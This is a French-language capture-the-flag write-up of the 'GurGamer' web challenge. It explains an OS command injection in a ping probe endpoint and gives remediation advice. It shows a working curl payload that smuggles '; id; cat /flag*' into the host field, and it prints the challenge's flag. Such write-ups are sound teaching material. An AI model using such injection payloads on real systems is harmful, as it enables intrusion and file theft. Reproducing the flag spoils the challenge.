---
title: "HackTheWeb CTF 2026 : GurGamer (Web, Command Injection)"
description: "Un probe réseau qui concatène l'hôte dans une commande shell."
date: 2026-12-10 16:10:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, command-injection, rce]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Injection de commande OS |
| **Difficulté** | Facile (100 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{24b6c4f21d1ee81208ddc3eab5136100}` |
| **Résolu par** | **0xR3v3ng3r** |

---

![GurGamer : aperçu](/assets/img/posts/hacktheweb/hacktheweb-gurgamer-01-brief.svg){: .shadow .rounded-10 }


### Injection de commande OS dans un « probe » réseau

**Présentation.** GurGamer est un panneau d'hébergement de serveurs de jeu. Chaque serveur a un
onglet « Network » avec un outil « Server Query » qui teste si un hôte est joignable depuis les
nœuds de la plateforme. Briefing : *« look closely at how the probe runs its check against whatever
host you hand it. »*

**Reconnaissance.** Le formulaire (`id="probe-form"`, champ `host`) est piloté en JavaScript. En
testant les endpoints probables, on trouve **`/api/probe`** :

```bash
curl -s -X POST "$BASE/api/probe" --data "host=127.0.0.1"
# {"ok":false,"command":"ping -c 1 -W 2 127.0.0.1","output":"ping: ..."}
```

**Analyse de la vulnérabilité.** La réponse JSON **expose la commande exécutée** :
`ping -c 1 -W 2 <host>`. L'hôte fourni est concaténé dans une ligne de commande shell sans
validation ni échappement - **injection de commande OS**. On enchaîne une seconde commande avec
`;`.

**Exploitation.**

```bash
curl -s -X POST "$BASE/api/probe" --data-urlencode "host=127.0.0.1; id; cat /flag* 2>&1"
# "output":"uid=1100(gurgamer) ... \nWEBVERSE{...}\nping: ..."
```

**Exploit.** Le code ci-dessus constitue l'exploit complet de ce challenge (bibliotheque standard de Python uniquement).

**Flag :** `WEBVERSE{24b6c4f21d1ee81208ddc3eab5136100}`

**Logique de la faille.** Le code passe l'entrée utilisateur à un **shell** - typiquement
`os.system("ping -c 1 -W 2 " + host)` ou `shell=True` en Python. Le shell interprète alors les
métacaractères (`;`, `|`, `$()`, `&&`), si bien que `host` n'est plus un argument mais une portion
de script. C'est la même racine que toutes les injections : une donnée est évaluée comme du code
par un sous-système (ici l'interpréteur de commandes). Le fait de renvoyer la commande et sa sortie
brute dans la réponse aggrave encore la fuite d'information.

**Remédiation.** Ne pas invoquer de shell. Exécuter le binaire directement avec un **tableau
d'arguments** (`subprocess.run(["ping","-c","1","-W","2",host], shell=False)`), de sorte que `host`
reste un argument unique non interprété. Valider en plus `host` par **liste blanche** (regex
stricte d'IPv4/IPv6 ou de nom de domaine), limiter la longueur, et idéalement résoudre/contrôler la
cible pour éviter aussi le SSRF. Ne jamais renvoyer la commande ni la sortie brute au client :
retourner un simple booléen « joignable / injoignable ». Faire tourner le service en moindre
privilège, dans un environnement sans fichier sensible accessible.


![GurGamer : exécution](/assets/img/posts/hacktheweb/hacktheweb-gurgamer-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **0xR3v3ng3r***
